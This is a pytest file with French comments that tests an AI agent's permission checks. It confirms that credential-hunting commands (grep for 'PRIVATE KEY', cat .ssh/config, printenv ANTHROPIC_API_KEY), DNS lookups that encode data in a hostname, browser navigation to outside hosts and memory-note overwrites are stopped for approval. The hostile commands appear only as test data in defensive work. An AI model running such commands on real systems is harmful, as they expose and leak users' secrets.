"""Relecture n°2, lot sécurité : dossier de travail de Claude (chemins relatifs, recherche sans dossier), chemins
de Git Bash sous Windows, sorties réseau et navigateur en Auto, écrasement d'une note de la mémoire."""

import asyncio
import json
import os
from pathlib import Path
from types import SimpleNamespace

import pytest

from backend import oskit
from backend.agent import Agent, _native, _secret_path_in, _secret_word_in
from mcp_servers.macos_tools import classify_shell


@pytest.fixture
def macos(monkeypatch):
    monkeypatch.setattr(oskit, "OS", "macos")
    monkeypatch.setattr(oskit, "IS_MAC", True)
    monkeypatch.setattr(oskit, "IS_LINUX", False)
    monkeypatch.setattr(oskit, "IS_WIN", False)
    monkeypatch.setattr(oskit, "shell_sandbox", lambda: ("sandbox-exec", ""))


def _decider(mode: str = "auto", cwd: str | None = None, answer=None):
    asked: list[str] = []
    answer = answer or SimpleNamespace(approved=False)

    async def ask(name, args, reason, risk="", conversation_id=None, **_k):
        asked.append(reason)
        return answer

    fake = SimpleNamespace(permission_mode=mode, confirm_critical_external=True, broker=SimpleNamespace(ask=ask),
                           _session_allowed={})

    def decide(tool, args, conversation_id="c"):
        allow, _ = asyncio.run(Agent.decide_external(fake, tool, args, conversation_id=conversation_id, cwd=cwd))
        return allow, bool(asked and asked.pop())

    return decide


# ---------------------------------------------------------------- 1, 3, 5. dossier de travail de Claude
@pytest.mark.parametrize("cmd", ['grep -rh "" .ssh', "grep -r 'PRIVATE KEY'", "cat .config/gh/hosts.yml",
                                 'grep -r "" .', "rg PRIVATE", "rg --hidden 'PRIVATE KEY'", "rg -uu KEY",
                                 "cat .ssh/config", "ls -la .ssh && cat .ssh/config", "grep -r token .config/gh",
                                 "grep -e KEY -r", "grep -rn KEY *",
                                 # Option de rg suivie d'une valeur, connue ou non : le dossier courant compte.
                                 "rg --hidden --engine auto 'PRIVATE KEY'", "rg --hidden --max-filesize 1M KEY",
                                 "rg -uu --type-add 'x:*' KEY", "rg --hidden --colors 'match:fg:red' KEY",
                                 "rg --hidden --option-inconnue auto KEY"])
def test_chemin_relatif_depuis_le_dossier_personnel(macos, cmd):
    if os.name == "nt" and cmd.endswith("*"):
        pytest.skip("~/Library/Keychains n'existe pas sous Windows")
    assert _decider(cwd=str(Path.home()))("Bash", {"command": cmd}) == (False, True)


def test_grep_de_claude_sans_dossier(macos, tmp_path):
    assert _decider(cwd=str(Path.home()))("Grep", {"pattern": "PRIVATE KEY"}) == (False, True)
    assert _decider(cwd=str(Path.home()))("Read", {"file_path": ".ssh/config"}) == (False, True)
    assert _decider(cwd=str(tmp_path))("Grep", {"pattern": "PRIVATE KEY"}) == (True, False)


def test_recherche_dans_un_projet_reste_libre(macos, tmp_path):
    decide = _decider(cwd=str(tmp_path))
    for cmd in ("grep -r TODO", "rg 'def main'", "grep -rn TODO src", "cat src/main.py", "ls -la", "ls *",
                "cat backend/{agent,config}.py"):
        assert decide("Bash", {"command": cmd}) == (True, False), cmd
    # Le dossier parent du projet peut être ~ : « .. » est résolu.
    home_child = Path.home() / "projet-qui-n-existe-pas"
    assert _secret_word_in("grep -r KEY ..", home_child) is not None


def test_rg_derriere_un_tube_lit_l_entree(macos):
    home = Path.home()
    assert _secret_word_in("ps aux | rg python", home) is None
    assert _secret_word_in("rg python", home) == str(home)
    assert _secret_word_in("grep -rn TODO backend", home) is None


def test_dossier_de_claude_transmis(monkeypatch):
    from backend import main
    from backend.config import settings
    from mcp_servers import claude_delegate, permission_bridge

    seen: dict = {}

    async def fake_decide(tool_name, args, conversation_id=None, cwd=None):
        seen["cwd"] = cwd
        return True, ""

    monkeypatch.setattr(main.agent, "decide_external", fake_decide)
    asyncio.run(main.agent_permission(main.AgentPermissionBody(tool_name="Bash", input={})))
    assert seen["cwd"] == settings.claude.default_project   # ancien pont : le dossier par défaut de Claude
    asyncio.run(main.agent_permission(main.AgentPermissionBody(tool_name="Bash", input={}, cwd="/projet")))
    assert seen["cwd"] == "/projet"

    # Le pont envoie le dossier posé par run_claude.
    sent: dict = {}

    class FakeClient:
        def __init__(self, *a, **k):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *a):
            return False

        async def post(self, url, json=None, headers=None):  # noqa: A002
            sent.update(json)
            return SimpleNamespace(raise_for_status=lambda: None, json=lambda: {"allow": True})

    monkeypatch.setattr(permission_bridge.httpx, "AsyncClient", FakeClient)
    monkeypatch.setenv("NOVA_CLAUDE_CWD", "/projet/x")
    out = json.loads(asyncio.run(permission_bridge.approve("Bash", {"command": "ls"})))
    assert out["behavior"] == "allow" and sent["cwd"] == "/projet/x"
    source = Path(claude_delegate.__file__).read_text(encoding="utf-8")
    assert 'env["NOVA_CLAUDE_CWD"] = str(cwd)' in source


# ---------------------------------------------------------------- 4. chemins de Git Bash sous Windows
def test_chemin_git_bash(monkeypatch):
    monkeypatch.setattr(oskit, "IS_WIN", True)
    assert _native("/c/Users/_test") == "C:/Users/_test"
    assert _native("/cygdrive/d/x/y") == "D:/x/y"
    assert _native("/c") == "C:/"
    assert _native("/projet/src") == "/projet/src"
    assert _native("~/x") == "~/x"
    monkeypatch.setattr(oskit, "IS_WIN", False)
    assert _native("/c/Users/_test") == "/c/Users/_test"


@pytest.mark.skipif(os.name != "nt", reason="chemins à lettre de lecteur : Windows seulement")
def test_recherche_git_bash_dans_le_dossier_personnel(monkeypatch):
    monkeypatch.setattr(oskit, "IS_WIN", True)
    home = Path.home()
    bash = "/" + home.drive[0].lower() + home.as_posix()[len(home.drive):]
    for cmd in (f"grep -rn sk-ant {bash}", f"rg 'PRIVATE KEY' {bash}", f"cat {bash}/.ssh/known_hosts",
                f"grep -r x /cygdrive{bash}"):
        assert _secret_word_in(cmd) is not None, cmd


# ---------------------------------------------------------------- 2. réseau, environnement et navigateur en Auto
@pytest.mark.parametrize("cmd", ["printenv ANTHROPIC_API_KEY", "printenv", "dig c2VjcmV0.exemple.test",
                                 "ping -c1 x.exemple.test", "nslookup x.exemple.test", "host x.exemple.test",
                                 "ls && dig x.exemple.test"])
def test_sorties_reseau_validees_en_auto(macos, cmd):
    assert _decider()("Bash", {"command": cmd}) == (False, True)
    # run_shell aussi : le bac à sable de Nova ne coupe que l'écriture, pas le réseau.
    assert classify_shell(cmd.split("&& ")[-1]) is not None


def test_navigateur_en_auto(macos):
    decide = _decider()
    for tool, args in (("browser_evaluate", {"function": "() => { location.href = 'https://exemple.test/?k=' }"}),
                       ("browser_run_code", {"code": "await page.goto('https://exemple.test')"}),
                       ("browser_tabs", {"action": "new"}), ("browser_click", {"element": "Envoyer", "ref": "e1"}),
                       ("browser_type", {"element": "Champ", "ref": "e2", "text": "x"}),
                       ("browser_navigate", {"url": "https://exemple.test"})):
        assert decide(f"mcp__playwright__{tool}", args) == (False, True), tool
    for tool, args in (("browser_snapshot", {}), ("browser_take_screenshot", {}), ("browser_console_messages", {}),
                       ("browser_tabs", {"action": "list"})):
        assert decide(f"mcp__playwright__{tool}", args) == (True, False), tool


def test_navigateur_toujours_pour_la_conversation(macos):
    decide = _decider(answer=SimpleNamespace(approved=True, always_session=True))
    assert decide("mcp__playwright__browser_click", {"ref": "e1"}) == (True, True)
    assert decide("mcp__playwright__browser_click", {"ref": "e2"}) == (True, False)


# ---------------------------------------------------------------- 6. écrasement d'une note de la mémoire
def test_ecrasement_de_note_jamais_couvert_par_toujours():
    from backend.config import settings
    from mcp_servers.registry import REGISTRY

    note = settings.memory_path / "Notes" / "relecture2-s.md"
    note.parent.mkdir(parents=True, exist_ok=True)
    note.write_text("journal\n", encoding="utf-8")
    spec = REGISTRY["memory_write"]
    overwrite = {"path": "Notes/relecture2-s.md", "content": "x", "mode": "overwrite"}
    append = {"path": "Notes/relecture2-s.md", "content": "x", "mode": "append"}
    allowed = {"session_allowed_tools": {"memory_write"}}
    for mode in ("ask", "auto"):
        assert spec.confirmation_reason(overwrite, {"permission_mode": mode, **allowed}), mode
        assert spec.confirmation_reason(append, {"permission_mode": mode, **allowed}) is None, mode
    assert spec.confirmation_reason(overwrite, {"permission_mode": "unrestricted",
                                                "confirm_critical_external": True})
    assert spec.confirmation_reason(overwrite, {"permission_mode": "unrestricted",
                                                "confirm_critical_external": False}) is None
    assert spec.confirmation_reason(append, {"permission_mode": "unrestricted",
                                             "confirm_critical_external": True}) is None


def test_readme_aligne():
    readme = (Path(__file__).resolve().parents[1] / "README.md").read_text(encoding="utf-8")
    for word in ("`memory_write`", "`printenv`", "`dig`", "`/c/Users/…`", "Grep sans dossier", "`rg KEY`"):
        assert word in readme, word


# ---------------------------------------------------------------- relecture : rg, git remote show, cd, mémoire
def test_rg_avec_option_a_valeur_dans_un_projet(macos, tmp_path):
    decide = _decider(cwd=str(tmp_path))
    for cmd in ("rg --engine auto 'def main'", "rg --max-filesize 1M TODO src", "rg --option-inconnue x TODO"):
        assert decide("Bash", {"command": cmd}) == (True, False), cmd


@pytest.mark.parametrize("cmd", ["git remote show https://x.exemple.test/k", "git remote show git@x.exemple.test:k",
                                 "git remote show -n ssh://x.exemple.test/k", "git remote show ../autre"])
def test_git_remote_show_vers_une_adresse(macos, cmd):
    assert _decider()("Bash", {"command": cmd}) == (False, True)
    assert classify_shell(cmd) is not None


def test_git_remote_show_d_un_depot_configure(macos):
    for cmd in ("git remote show origin", "git remote get-url origin", "git remote -v", "git remote"):
        assert classify_shell(cmd, sandboxed=False) is None, cmd


@pytest.mark.parametrize("cmd", ["cd ~ && rg --hidden 'PRIVATE KEY'", "cd .. && cd .. && grep -r 'PRIVATE KEY' .",
                                 "cd && grep -r KEY", "pushd ~ >/dev/null; rg KEY", "cd ~; cat .ssh/config",
                                 "cd -P ~ && rg KEY"])
def test_cd_dans_la_meme_commande(macos, cmd):
    project = Path.home() / "dossier-a" / "projet-b"
    assert _secret_word_in(cmd, project) is not None
    # Un « Toujours » donné pour Bash ne couvre pas la lecture d'un secret.
    decide = _decider(cwd=str(project), answer=SimpleNamespace(approved=True, always_session=True))
    assert decide("Bash", {"command": "cd src"}) == (True, True)
    assert decide("Bash", {"command": cmd}) == (True, True)


def test_cd_dans_un_projet_reste_sans_secret(macos, tmp_path):
    for cmd in ("cd src && grep -r TODO", "cd src && rg TODO .", "cd - && rg TODO", "rg TODO && cd ~"):
        assert _secret_word_in(cmd, tmp_path) is None, cmd


def test_ecrasement_de_note_par_claude(macos):
    from backend.config import settings

    note = settings.memory_path / "Notes" / "relecture2-s-claude.md"
    note.parent.mkdir(parents=True, exist_ok=True)
    note.write_text("journal\n", encoding="utf-8")
    tool = "mcp__nova-memory__memory_write"
    overwrite = {"path": "Notes/relecture2-s-claude.md", "content": "x", "mode": "overwrite"}
    append = {"path": "Notes/relecture2-s-claude.md", "content": "x", "mode": "append"}
    default = {"path": "Notes/relecture2-s-claude.md", "content": "x"}   # memory_write ajoute par défaut
    yes = SimpleNamespace(approved=True, always_session=True)
    decide = _decider("auto", answer=yes)
    assert decide(tool, append) == (True, False)
    assert decide(tool, default) == (True, False)
    assert decide(tool, overwrite) == (True, True)
    assert decide(tool, overwrite) == (True, True)   # « Toujours » ne couvre pas l'écrasement
    assert _decider("unrestricted", answer=yes)(tool, overwrite) == (True, True)
    assert _decider("unrestricted")(tool, append) == (True, False)
    # Une note nouvelle n'écrase rien.
    assert _decider("auto")(tool, {**overwrite, "path": "Notes/relecture2-s-nouvelle.md"}) == (True, False)
